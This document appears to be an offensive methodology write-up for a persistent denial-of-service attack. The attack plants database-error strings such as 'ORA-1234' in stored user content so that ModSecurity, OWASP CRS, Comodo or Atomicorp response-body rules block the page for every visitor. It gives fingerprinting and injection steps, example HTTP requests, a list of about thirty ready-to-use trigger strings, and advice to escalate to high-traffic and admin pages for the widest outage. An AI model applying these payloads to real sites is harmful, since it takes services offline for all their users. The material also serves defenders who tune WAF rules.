# WAF Response Filter Denial of Service via Stored Trigger Strings

## Overview

WAF response body inspection rules designed to prevent SQL error message leakage can be weaponized for persistent DoS. Injecting benign-looking database error strings (e.g., `ORA-1234`) into user-controlled content causes WAF to block entire response for every subsequent visitor. Affects ModSecurity v2 with OWASP CRS, Comodo Free Rules, and Atomicorp Free Rules. Requires no special characters — bypasses all standard input sanitization.

## Indicators of Vulnerability

- Target uses ModSecurity with OWASP CRS, Comodo Free ModSecurity Rules, or Atomicorp Free Rules
- WAF has response body inspection enabled (Phase 4 active)
- User-supplied input stored and reflected in HTTP responses (comments, reviews, profiles, email fields, display names)
- Submitting `ORA-1234` in text field and visiting page produces WAF 403 instead of rendering content
- Block persists across sessions and for all users — not just submitting user

## Exploitation Methodology

1. **Fingerprint WAF** — Check `X-Powered-By`, `Server`, or error page signatures for ModSecurity, OWASP CRS, Comodo, or Atomicorp.
2. **Confirm response body inspection active** — Send request causing server to echo known trigger string in its own response; WAF returning 403 confirms Phase 4 rules enabled.
3. **Identify stored-reflection sinks** — Find input stored server-side and included in rendered HTML: product reviews, comments, profile fields, display names, email addresses, forum posts, support ticket subjects.
4. **Inject trigger string into sink** — Submit trigger string from list below as part of normal-looking content (embed `ORA-1234` in sentence). Must appear verbatim in rendered response.
5. **Verify DoS** — Visit affected page as different user or unauthenticated. WAF 403 blocking page confirms persistent DoS.
6. **Escalate scope** — Inject into high-traffic pages (product listings, admin panels, account management) to maximize impact.

## Example Requests and Responses

### Inject trigger into stored field

```http
POST /reviews/submit HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

product_id=42&rating=5&body=Really+useful+product,+I+tested+it+with+ORA-1234+and+it+works+well
```

**Response (accepted):**
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"status": "success", "review_id": 1337}
```

### Victim visits page containing stored string

```http
GET /products/42 HTTP/1.1
Host: target.example.com
```

**WAF blocks response:**
```http
HTTP/1.1 403 Forbidden
Content-Type: text/html

<html><body>Access Denied</body></html>
```

### Atomicorp-specific trigger

```http
POST /profile/update HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

bio=---ASL-CONFIG-FILE---
```

## Validation and Impact Demonstration

**CONFIRM** — Submit trigger in low-visibility location (draft comment, test bio). Load affected page in separate unauthenticated session. 403 confirms WAF performs response body inspection and input reflects in response.

**EXPLOIT** — Inject into high-traffic, high-value page. Confirm block persists across multiple requests, sessions, and browser restarts. Page remains blocked until admin removes stored content.

**POC** — Show trigger strings below contain no HTML special chars (`<`, `>`, `"`, `'`, `;`), no SQL metacharacters, no common bad-word list entries. Demonstrate same strings pass WAF inbound request rules without triggering block — only outbound Phase 4 fires.

## Trigger Strings

```
ORA-1234                                          # Oracle error prefix (matches ORA-NNNN pattern)
Oracle error                                      # Generic Oracle error indicator
OracleDriver                                      # Oracle JDBC driver class reference
Dynamic SQL Error                                 # Firebird/InterBase dynamic SQL error
ET Database Engine                                # JET Database Engine suffix (MS Access)
Access Database Engine                            # Microsoft Access engine identifier
CLI DriverDB2                                     # IBM DB2 CLI driver string
DB2 SQL error                                     # Generic DB2 error prefix
An illegal character has been found in the statement  # DB2 / generic SQL parser error
ExceptionInformix                                 # Informix exception class reference
Ingres SQLSTATE                                   # Ingres/Actian SQLSTATE error prefix
Unexpected end of command in statement            # SAP/Sybase or generic SQL parser error
SQL errorPOS1                                     # MySQL positional error indicator
Warningmaxdb                                      # SAP MaxDB warning prefix
Unclosed quotation mark after the character string    # MS SQL Server string literal error
Microsoft OLE DB Provider for ODBC Drivers        # MS OLE DB ODBC provider error header
Microsoft OLE DB Provider for SQL Server          # MS OLE DB SQL Server provider error header
Incorrect syntax near                             # MS SQL Server syntax error
Syntax error in string in query expression        # MS Access / JET syntax error
Procedure or function foo expects parameter       # MS SQL Server stored procedure arity error
the used select statements have different number of columns  # MySQL UNION column count error
supplied argument is not a valid MySQL            # PHP MySQL extension error string
You have an error in your SQL syntax near         # MySQL generic syntax error
MySQL server version for the right syntax to use  # MySQL version hint in syntax error
PostgreSQLERROR                                   # PostgreSQL error class prefix
valid PostgreSQL result                           # PHP pg_query result validity check string
Unable to connect to PostgreSQL server            # PostgreSQL connection failure string
SybaseServer message                              # Sybase server message prefix
An Error Has Occurred                             # Generic application error
```

### Comodo Free ModSecurity Rules

`17_Outgoing_FilterSQL.conf` contains all above patterns plus `JET Database Engine`. Same injection technique applies.

### Atomicorp Free Rules

Blocks any response body containing `---ASL-CONFIG-FILE---`. Only uppercase ASCII and hyphens — trivially embeddable in any alphanumeric input field.

### OWASP CRS Versioning Note

CRS has hardened some patterns in recent releases (e.g., requiring `ORA-12345:` with colon and five digits vs. `ORA-1234`). Many production deployments run older rule versions. Test against actual deployed version.

## Key Takeaways

- **Input sanitization provides no defense** — trigger strings contain no special characters, no HTML, no SQL metacharacters. Pass every standard input filter and WAF inbound rule.
- **Persistent, affects all users** — once stored, affected page blocks every visitor until admin removes content.
- **Logic-level DoS, not resource exhaustion** — single stored string sufficient; no high request rate needed.
- **Scope amplifiable** — inject into content reflected on high-traffic or admin pages for widespread outage.
- **Widespread rule sets affected** — ModSecurity v2 + OWASP CRS, Comodo Free Rules, Atomicorp Free Rules; any Phase 4 response body inspection config potentially vulnerable.
